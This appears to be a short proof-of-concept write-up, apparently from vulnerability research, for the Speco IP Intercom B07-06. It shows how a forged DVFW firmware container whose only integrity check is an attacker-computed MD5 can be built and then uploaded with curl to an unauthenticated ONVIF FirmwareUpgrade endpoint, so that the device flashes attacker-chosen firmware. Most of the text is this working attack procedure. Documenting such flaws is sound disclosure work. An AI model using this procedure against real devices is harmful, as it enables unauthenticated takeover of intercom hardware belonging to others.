# PoC — Speco IP Intercom B07-06 (static, not executed)

`build_dvfw.py` builds the DVFW container accepted by `bin/fwupgrade` and by the HTTP upload
handlers. It writes the 60-byte header (mark `DVFW`, magic `0x55bb67bd`, one node named `apps`
with partition size `0x400000`) and stores `MD5(payload)` in the node — the only integrity value
the updater checks.

```sh
# 1. build a container from an attacker-chosen payload (1024 .. 8388608 bytes total)
python3 build_dvfw.py payload.bin evil.bin

# 2. upload it to the unauthenticated ONVIF endpoint (no credentials)
curl -i -X POST http://<device>/FirmwareUpgrade \
     -H 'Content-Type: application/octet-stream' \
     --data-binary @evil.bin
```

Expected (from the code): `HTTP/1.1 200 OK`; the device writes `/var/TMPFW.bin`, runs
`/fwup/upgrade.sh /var/TMPFW.bin /dev/mtdblock6 1`, `fwupgrade` accepts the attacker-computed
MD5, erases and rewrites `/dev/mtdblock6` and reboots.

Self-test used during verification (no device involved): applying the script to `app.bin[0x3c:]`
reproduces the official `app.bin` byte for byte.
